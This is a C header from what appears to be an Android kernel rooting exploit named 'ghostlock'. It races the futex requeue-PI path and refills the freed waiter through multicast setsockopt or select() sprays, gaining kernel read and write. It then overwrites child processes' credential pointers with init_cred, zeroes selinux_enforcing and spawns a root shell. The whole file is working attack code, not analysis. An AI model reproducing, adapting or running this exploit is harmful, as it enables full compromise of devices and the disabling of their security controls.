#ifndef GL_STAMP_H
#define GL_STAMP_H

#include "gl_log.h"
#include "gl_profile.h"

#ifndef FUTEX_PRIVATE_FLAG
#define FUTEX_PRIVATE_FLAG 128
#endif
#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif
#ifndef __NR__newselect
#define __NR__newselect 142
#endif

#include <sys/resource.h>

#define GLS_STAMP_MAX 512u
#define GLS_WAKE_STATE 3u
#define GLS_PRIO 0u
#define GLS_WAIT_MS 20000u
#define GLS_SLOT_COUNT 48u
#define GLS_FAKE_TASK_OFF 0x0ULL
#define GLS_LOCK_OFF 0x840ULL
#define GLS_UUID_PARK_OFF 0x1800ULL
#define GLS_SELINUX_ZERO_OFF 0x3800ULL
#define GLS_CHILD_BURST 4
#define GLS_CHILD_MAX 16
#define GLS_WALK_DEPTH 6
#define GLS_READ_RETRY 3u
#define GLS_PROBE_TRIES 8u

#define GLS_WAITER_SIZE (g_profile.layout.waiter_size)
#define GLS_WAKE_OFF (g_profile.layout.waiter_wake_state_off)
#define GLS_PRIO_OFF (g_profile.layout.waiter_prio_off)
#define GLS_STAMP_METHOD (g_profile.layout.stamp_method)
#define GLS_STAMP_NFDS (g_profile.layout.stamp_nfds ? g_profile.layout.stamp_nfds : 320u)
#define GLS_SELECT_MAX_NFDS 4096
#define GLS_SELECT_MAX_SET (GLS_SELECT_MAX_NFDS / 8)
#define GLS_MCAST_SIZE (g_profile.layout.mcast_copy_size)
#define GLS_SLOT_STRIDE (g_profile.layout.lock_anchor_stride)
#define GLS_UUID_PATH "/proc/sys/kernel/random/uuid"
#define GLS_CHILD_COMM "glr00t!!"
#define GLS_PROOF "/data/local/tmp/ghostlock.proof"

static uint32_t gls_f_wait, gls_f_target, gls_f_chain;
static int gls_stamp_sock = -1;
static atomic_int gls_waiter_tid, gls_waiter_ready, gls_waiter_waiting, gls_owner_started;
static atomic_int gls_consumer_go, gls_consumer_done, gls_all_done;
static atomic_int gls_req, gls_ack;
static atomic_int gls_teardown, gls_owner_done;
static atomic_ullong gls_req_pc, gls_req_target;
static atomic_uint gls_cur_off;
static unsigned gls_slot;

static const char *gls_state_path(void) {
    const char *env = getenv("GHOSTLOCK_STAMPCRED_STATE");
    return (env && *env) ? env : "/data/local/tmp/.ghostlock_stampcred";
}

static int gls_state_load(unsigned *found, unsigned *cursor) {
    *found = GLS_MCAST_SIZE;
    *cursor = g_profile.layout.mcast_waiter_off;
    int fd = open(gls_state_path(), O_RDONLY);
    if (fd < 0)
        return 0;
    char line[64] = {0};
    ssize_t n = read(fd, line, sizeof(line) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    unsigned f = GLS_MCAST_SIZE, c = 0;
    if (sscanf(line, "stamp %u %u", &f, &c) >= 1) {
        if (f + GLS_WAITER_SIZE <= GLS_MCAST_SIZE)
            *found = f;
        if (c + GLS_WAITER_SIZE <= GLS_MCAST_SIZE)
            *cursor = c;
        return 1;
    }
    return 0;
}

static void gls_state_save(unsigned found, unsigned cursor) {
    char line[64];
    int len = snprintf(line, sizeof(line), "stamp %u %u\n", found, cursor);
    if (len <= 0)
        return;
    int fd = open(gls_state_path(), O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0)
        return;
    if (write(fd, line, (size_t)len) == len)
        fsync(fd);
    close(fd);
}

static long gls_futex(uint32_t *uaddr, int op, uint32_t val, const void *timeout,
                      uint32_t *uaddr2) {
    return syscall(__NR_futex, uaddr, op, val, timeout, uaddr2, 0);
}

static gl_word gls_scratch(uint64_t off) {
    return (gl_word)g_profile.addr.scratch_base + (gl_word)off;
}

static gl_word gls_lock_for(unsigned slot) {
    return gls_scratch(GLS_LOCK_OFF) + (gl_word)slot * GLS_SLOT_STRIDE;
}

static void gls_build_waiter(uint8_t *w, gl_word pc, gl_word target, gl_word lock) {
    memset(w, 0, GLS_WAITER_SIZE);
    slab_word(w, RTW_PARENT_COLOR, pc);
    slab_word(w, RTW_RB_RIGHT, 0);
    slab_word(w, RTW_RB_LEFT, target);
    slab_word(w, RTW_TASK, gls_scratch(GLS_FAKE_TASK_OFF));
    slab_word(w, RTW_LOCK, lock);
    if (GLS_WAKE_OFF)
        slab_u32(w, GLS_WAKE_OFF, GLS_WAKE_STATE);
    slab_u32(w, GLS_PRIO_OFF, GLS_PRIO);
}

static void gls_build_stamp(uint8_t *stamp, gl_word pc, gl_word target, gl_word lock,
                            unsigned off) {
    uint8_t w[GLS_STAMP_MAX];
    memset(stamp, 0, GLS_MCAST_SIZE);
    gls_build_waiter(w, pc, target, lock);
    memcpy(stamp + off, w, GLS_WAITER_SIZE);
}

struct gls_tv32 {
    int32_t tv_sec;
    int32_t tv_usec;
};

static void gls_widen_fdtable(int nfds) {
    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0 && rl.rlim_cur < (rlim_t)(nfds + 128)) {
        rl.rlim_cur = (rl.rlim_max < (rlim_t)(nfds + 128)) ? rl.rlim_max
                                                           : (rlim_t)(nfds + 128);
        setrlimit(RLIMIT_NOFILE, &rl);
    }
    int pfd[2];
    if (pipe(pfd) != 0)
        return;
    int wr = nfds + 64;
    if (dup2(pfd[1], wr) >= 0 && pfd[1] != wr)
        close(pfd[1]);
    for (int fd = 3; fd < nfds; fd++) {
        if (fd == pfd[0] || fd == wr)
            continue;
        dup2(pfd[0], fd);
    }
}

static void gls_stamp_select(const uint8_t *w, unsigned off) {
    int nfds = (int)GLS_STAMP_NFDS;
    if (nfds < 64)
        nfds = 64;
    if (nfds > GLS_SELECT_MAX_NFDS)
        nfds = GLS_SELECT_MAX_NFDS;
    int set_bytes = nfds / 8;
    int total = 3 * set_bytes;
    int woff = (int)off;
    if (woff < 0)
        woff = 0;
    if (woff > total)
        woff = total;
    uint8_t flat[3 * GLS_SELECT_MAX_SET];
    memset(flat, 0, (size_t)total);
    size_t avail = (size_t)(total - woff);
    size_t n = (size_t)GLS_WAITER_SIZE < avail ? (size_t)GLS_WAITER_SIZE : avail;
    memcpy(flat + woff, w, n);
    struct gls_tv32 tv = {0, 50000};
    uint8_t work[3 * GLS_SELECT_MAX_SET];
    memcpy(work, flat, (size_t)total);
    syscall(__NR__newselect, nfds, work, work + set_bytes, work + 2 * set_bytes, &tv);
}

static unsigned gls_owner_core(void) {
    unsigned c = 0;
    while (c == WAITER_CORE || c == CONSUMER_CORE)
        c++;
    return c;
}

static void *gls_owner_fn(void *unused) {
    (void)unused;
    pin_core(gls_owner_core());
    if (gls_futex(&gls_f_target, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL)) {
        bad("stamp owner could not take the target lock, errno %d", errno);
        return NULL;
    }
    while (!atomic_load(&gls_waiter_ready))
        usleep(500);
    atomic_store(&gls_owner_started, 1);
    gls_futex(&gls_f_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL);
    while (!atomic_load(&gls_teardown))
        usleep(100000);
    gls_futex(&gls_f_target, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL);
    gls_futex(&gls_f_chain, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL);
    atomic_store(&gls_owner_done, 1);
    return NULL;
}

static void *gls_waiter_fn(void *unused) {
    (void)unused;
    pin_core(WAITER_CORE);
    atomic_store(&gls_waiter_tid, (int)syscall(__NR_gettid));
    if (gls_futex(&gls_f_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL)) {
        bad("stamp waiter could not take the chain lock, errno %d", errno);
        return NULL;
    }
    atomic_store(&gls_waiter_ready, 1);
    while (!atomic_load(&gls_owner_started))
        usleep(500);

    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    struct timespec timeout = {now.tv_sec + 5, now.tv_nsec};
    atomic_store(&gls_waiter_waiting, 1);
    gls_futex(&gls_f_wait, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, &timeout,
              &gls_f_target);

    uint8_t stamp[GLS_STAMP_MAX];
    int served = 0;
    for (;;) {
        while (atomic_load(&gls_req) == served && !atomic_load(&gls_all_done))
            __asm__ volatile("yield" ::: "memory");
        if (atomic_load(&gls_all_done))
            break;
        int want = atomic_load(&gls_req);
        gl_word pc = (gl_word)atomic_load(&gls_req_pc);
        gl_word target = (gl_word)atomic_load(&gls_req_target);
        gl_word lock = gls_lock_for(gls_slot % GLS_SLOT_COUNT);
        gls_slot++;
        if (GLS_STAMP_METHOD == 1) {
            uint8_t selw[GLS_STAMP_MAX];
            unsigned off = atomic_load(&gls_cur_off);
            gls_build_waiter(selw, pc, target, lock);
            atomic_store(&gls_consumer_done, 0);
            while (!atomic_load(&gls_consumer_done) && !atomic_load(&gls_all_done)) {
                atomic_store(&gls_consumer_go, 1);
                gls_stamp_select(selw, off);
            }
        } else {
            gls_build_stamp(stamp, pc, target, lock, atomic_load(&gls_cur_off));
            setsockopt(gls_stamp_sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, stamp,
                       GLS_MCAST_SIZE);
            atomic_store(&gls_consumer_done, 0);
            atomic_store(&gls_consumer_go, 1);
            while (!atomic_load(&gls_consumer_done) && !atomic_load(&gls_all_done))
                __asm__ volatile("yield" ::: "memory");
        }
        served = want;
        atomic_store(&gls_ack, served);
    }

    uint32_t dummy = 0x80000000u | (uint32_t)getpid();
    struct timespec expired = {0, 0};
    gls_futex(&dummy, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, &expired, NULL);
    while (!atomic_load(&gls_teardown))
        usleep(500);
    gls_futex(&gls_f_chain, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL);
    while (!atomic_load(&gls_owner_done))
        usleep(500);
    return NULL;
}

static void *gls_consumer_fn(void *unused) {
    (void)unused;
    pin_core(CONSUMER_CORE);
    int tid;
    while (!(tid = atomic_load(&gls_waiter_tid)))
        usleep(500);
    unsigned calls = 0;
    while (!atomic_load(&gls_all_done)) {
        while (!atomic_load(&gls_consumer_go) && !atomic_load(&gls_all_done))
            __asm__ volatile("yield" ::: "memory");
        if (atomic_load(&gls_all_done))
            break;
        int nice = (int)(calls % 19u) + 1;
        set_nice(tid, nice);
        usleep(CONSUMER_DELAY_US);
        atomic_store(&gls_consumer_go, 0);
        atomic_store(&gls_consumer_done, 1);
        calls++;
    }
    while (!atomic_load(&gls_teardown))
        usleep(500);
    return NULL;
}

static int gls_stamp(gl_word pc, gl_word target) {
    atomic_store(&gls_req_pc, (unsigned long long)pc);
    atomic_store(&gls_req_target, (unsigned long long)target);
    int req = atomic_load(&gls_req) + 1;
    atomic_store(&gls_req, req);
    unsigned waited = 0;
    while (atomic_load(&gls_ack) != req && waited < GLS_WAIT_MS) {
        usleep(1000);
        waited++;
    }
    return atomic_load(&gls_ack) == req;
}

static int gls_hex(char c) {
    if (c >= '0' && c <= '9')
        return c - '0';
    if (c >= 'a' && c <= 'f')
        return c - 'a' + 10;
    if (c >= 'A' && c <= 'F')
        return c - 'A' + 10;
    return -1;
}

static int gls_read_uuid16(unsigned char *out16) {
    int fd = open(GLS_UUID_PATH, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    char b[64] = {0};
    ssize_t n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    int nib = -1, k = 0;
    for (int i = 0; b[i] && k < 16; i++) {
        int v = gls_hex(b[i]);
        if (v < 0)
            continue;
        if (nib < 0) {
            nib = v;
            continue;
        }
        out16[k++] = (unsigned char)((nib << 4) | v);
        nib = -1;
    }
    return k == 16;
}

static int gls_read16(gl_word addr, unsigned char *out16) {
    gl_word bd = (gl_word)g_profile.addr.bootid_data;
    for (unsigned attempt = 0; attempt < GLS_READ_RETRY; attempt++) {
        if (!gls_stamp(addr, bd))
            return 0;
        unsigned char r[16];
        if (!gls_read_uuid16(r))
            continue;
        uint64_t hi = 0;
        for (int i = 0; i < 8; i++)
            hi |= (uint64_t)r[8 + i] << (i * 8);
        if (hi == (uint64_t)bd) {
            memcpy(out16, r, 16);
            return 1;
        }
    }
    return 0;
}

static int gls_read64(gl_word addr, gl_word *out) {
    unsigned char r[16];
    if (!gls_read16(addr, r))
        return 0;
    uint64_t v = 0;
    for (int i = 0; i < 8; i++)
        v |= (uint64_t)r[i] << (i * 8);
    *out = (gl_word)v;
    return 1;
}

static int gls_kptr(gl_word v) {
    return ((uint64_t)v >> 48) == 0xffff && (v & 7u) == 0;
}

static int gls_selftest(void) {
    gl_word got = 0;
    if (!gls_read64((gl_word)g_profile.addr.init_task + g_profile.layout.task_real_cred_off, &got))
        return 0;
    return got == (gl_word)g_profile.addr.init_cred;
}

static pid_t gls_children[GLS_CHILD_MAX];
static int gls_wake_fds[GLS_CHILD_MAX];
static int gls_child_count;
static int gls_release_w = -1;

static int gls_selinux_permissive(void) {
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    char c = '1';
    ssize_t n = read(fd, &c, 1);
    close(fd);
    return n == 1 && c == '0';
}

static void gls_child_main(int wake_fd, const struct gl_runtime *runtime, int no_shell,
                           int want_menu) {
    prctl(PR_SET_NAME, (unsigned long)GLS_CHILD_COMM, 0, 0, 0);
    for (;;) {
        unsigned char token;
        ssize_t n;
        do {
            n = read(wake_fd, &token, sizeof(token));
        } while (n < 0 && errno == EINTR);
        if (n != 1)
            for (;;)
                pause();
        if (getuid() != 0 || !gls_selinux_permissive())
            continue;
        set_shell_context();
        int fd = open(GLS_PROOF, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (fd >= 0) {
            char m[128];
            int len = snprintf(m, sizeof(m), "ROOTED uid=%u euid=%u\n", (unsigned)getuid(),
                               (unsigned)geteuid());
            if (len > 0)
                (void)!write(fd, m, (size_t)len);
            close(fd);
        }
        unsigned char go = 1;
        if (gls_release_w >= 0)
            (void)!write(gls_release_w, &go, 1);
        prepare_root_listener();
        _exit(gl_finish_root(runtime, no_shell, want_menu));
    }
}

static void gls_spawn_child(const struct gl_runtime *runtime, int no_shell, int want_menu) {
    if (gls_child_count >= GLS_CHILD_MAX)
        return;
    int wake[2];
    if (pipe(wake))
        return;
    pid_t p = fork();
    if (p == 0) {
        close(wake[1]);
        for (int i = 0; i < gls_child_count; i++)
            if (gls_wake_fds[i] >= 0)
                close(gls_wake_fds[i]);
        gls_child_main(wake[0], runtime, no_shell, want_menu);
        _exit(0);
    }
    if (p > 0) {
        close(wake[0]);
        gls_children[gls_child_count] = p;
        gls_wake_fds[gls_child_count] = wake[1];
        gls_child_count++;
    } else {
        close(wake[0]);
        close(wake[1]);
    }
}

static void gls_wake_children(void) {
    for (int i = 0; i < gls_child_count; i++) {
        if (gls_wake_fds[i] >= 0) {
            unsigned char token = 0x52;
            ssize_t n;
            do {
                n = write(gls_wake_fds[i], &token, sizeof(token));
            } while (n < 0 && errno == EINTR);
            close(gls_wake_fds[i]);
            gls_wake_fds[i] = -1;
        }
    }
}

static gl_word gls_find_child_task(void) {
    gl_word tasks = (gl_word)g_profile.addr.init_task + g_profile.layout.task_tasks_off;
    gl_word prev = 0;
    if (!gls_read64(tasks + GL_WORD, &prev) || !gls_kptr(prev))
        return 0;
    gl_word cur = prev - g_profile.layout.task_tasks_off;
    for (int i = 0; i <= GLS_WALK_DEPTH; i++) {
        unsigned char c[16];
        if (!gls_read16(cur + g_profile.layout.task_comm_off, c))
            return 0;
        if (memcmp(c, GLS_CHILD_COMM, 8) == 0) {
            good("stamp located the root task");
            return cur;
        }
        gl_word pv = 0;
        if (!gls_read64(cur + g_profile.layout.task_tasks_off + GL_WORD, &pv) || !gls_kptr(pv))
            return 0;
        cur = pv - g_profile.layout.task_tasks_off;
    }
    return 0;
}

static int gls_run_chain(const struct gl_runtime *runtime, int no_shell, int want_menu) {
    int pfd[2];
    if (pipe(pfd)) {
        bad("stamp release pipe failed, errno %d", errno);
        return 6;
    }
    gls_release_w = pfd[1];
    for (int i = 0; i < GLS_CHILD_BURST; i++)
        gls_spawn_child(runtime, no_shell, want_menu);
    usleep(60000);

    gl_word task = gls_find_child_task();
    if (!task) {
        bad("stamp could not locate a marked task in the list");
        close(pfd[0]);
        return 6;
    }

    if (!gls_stamp((gl_word)g_profile.addr.init_cred, task + g_profile.layout.task_real_cred_off) ||
        !gls_stamp((gl_word)g_profile.addr.init_cred, task + g_profile.layout.task_cred_off)) {
        bad("stamp credential writes could not start");
        close(pfd[0]);
        return 6;
    }
    good("stamp credential pointers overwritten");

    gls_stamp(gls_scratch(GLS_UUID_PARK_OFF), (gl_word)g_profile.addr.bootid_data);
    gls_stamp(gls_scratch(GLS_SELINUX_ZERO_OFF), (gl_word)g_profile.addr.selinux_enforcing);
    for (int i = 0; i < 20 && !gls_selinux_permissive(); i++)
        usleep(100000);
    if (gls_selinux_permissive())
        good("stamp selinux permissive");
    else
        info("stamp selinux still enforcing, waking anyway");

    gls_wake_children();

    unsigned char go = 0;
    unsigned waited = 0;
    for (;;) {
        ssize_t n = read(pfd[0], &go, 1);
        if (n == 1 || n == 0)
            break;
        if (n < 0 && errno != EINTR && errno != EAGAIN)
            break;
        if (waited++ >= GLS_WAIT_MS)
            break;
        usleep(1000);
    }
    close(pfd[0]);
    atomic_store(&gls_all_done, 1);
    if (go != 1) {
        atomic_store(&gls_teardown, 1);
        bad("stamp no child confirmed root");
        return 6;
    }
    for (;;)
        pause();
}

static int gl_stamp_root(const struct gl_runtime *runtime, int no_shell, int want_menu) {
    if (GLS_STAMP_METHOD == 1) {
        gls_widen_fdtable((int)GLS_STAMP_NFDS);
    } else {
        gls_stamp_sock = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (gls_stamp_sock < 0) {
            bad("stamp cannot open the stamping socket, errno %d", errno);
            return 2;
        }
    }

    pthread_t w, o, c;
    if (pthread_create(&o, NULL, gls_owner_fn, NULL) ||
        pthread_create(&w, NULL, gls_waiter_fn, NULL) ||
        pthread_create(&c, NULL, gls_consumer_fn, NULL)) {
        bad("stamp cannot start the race threads, errno %d", errno);
        return 2;
    }
    unsigned spun = 0;
    while ((!atomic_load(&gls_waiter_waiting) || !atomic_load(&gls_owner_started)) && spun++ < 3000)
        usleep(1000);
    if (!atomic_load(&gls_waiter_waiting) || !atomic_load(&gls_owner_started)) {
        bad("stamp race setup timed out");
        return 2;
    }
    usleep(200000);

    errno = 0;
    gls_futex(&gls_f_wait, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 1, (void *)(uintptr_t)1,
              &gls_f_target);
    if (errno != EDEADLK)
        bad("stamp cmp_requeue_pi returned errno %d, wanted %d", errno, EDEADLK);

    unsigned found = 0, cursor = 0;
    gls_state_load(&found, &cursor);
    unsigned step = GLS_WAITER_SIZE >= 8u ? 8u : 4u;
    int locked = -1;

    if (found + GLS_WAITER_SIZE <= GLS_MCAST_SIZE) {
        atomic_store(&gls_cur_off, found);
        info("stamp resuming learned offset %u", found);
        if (gls_selftest())
            locked = (int)found;
    }

    if (locked < 0) {
        unsigned off = cursor;
        while (off + GLS_WAITER_SIZE <= GLS_MCAST_SIZE) {
            unsigned next = off + step;
            gls_state_save(GLS_MCAST_SIZE, next);
            atomic_store(&gls_cur_off, off);
            info("stamp probing offset %u", off);
            for (unsigned t = 0; t < GLS_PROBE_TRIES; t++) {
                if (gls_selftest()) {
                    locked = (int)off;
                    break;
                }
            }
            if (locked >= 0)
                break;
            off = next;
        }
        if (locked < 0) {
            gls_state_save(GLS_MCAST_SIZE, 0);
            atomic_store(&gls_all_done, 1);
            atomic_store(&gls_teardown, 1);
            bad("stamp found no working offset, reboot and retry");
            return 6;
        }
    }

    gls_state_save((unsigned)locked, (unsigned)locked);
    good("stamp offset %d verified, read primitive live", locked);
    return gls_run_chain(runtime, no_shell, want_menu);
}

#endif
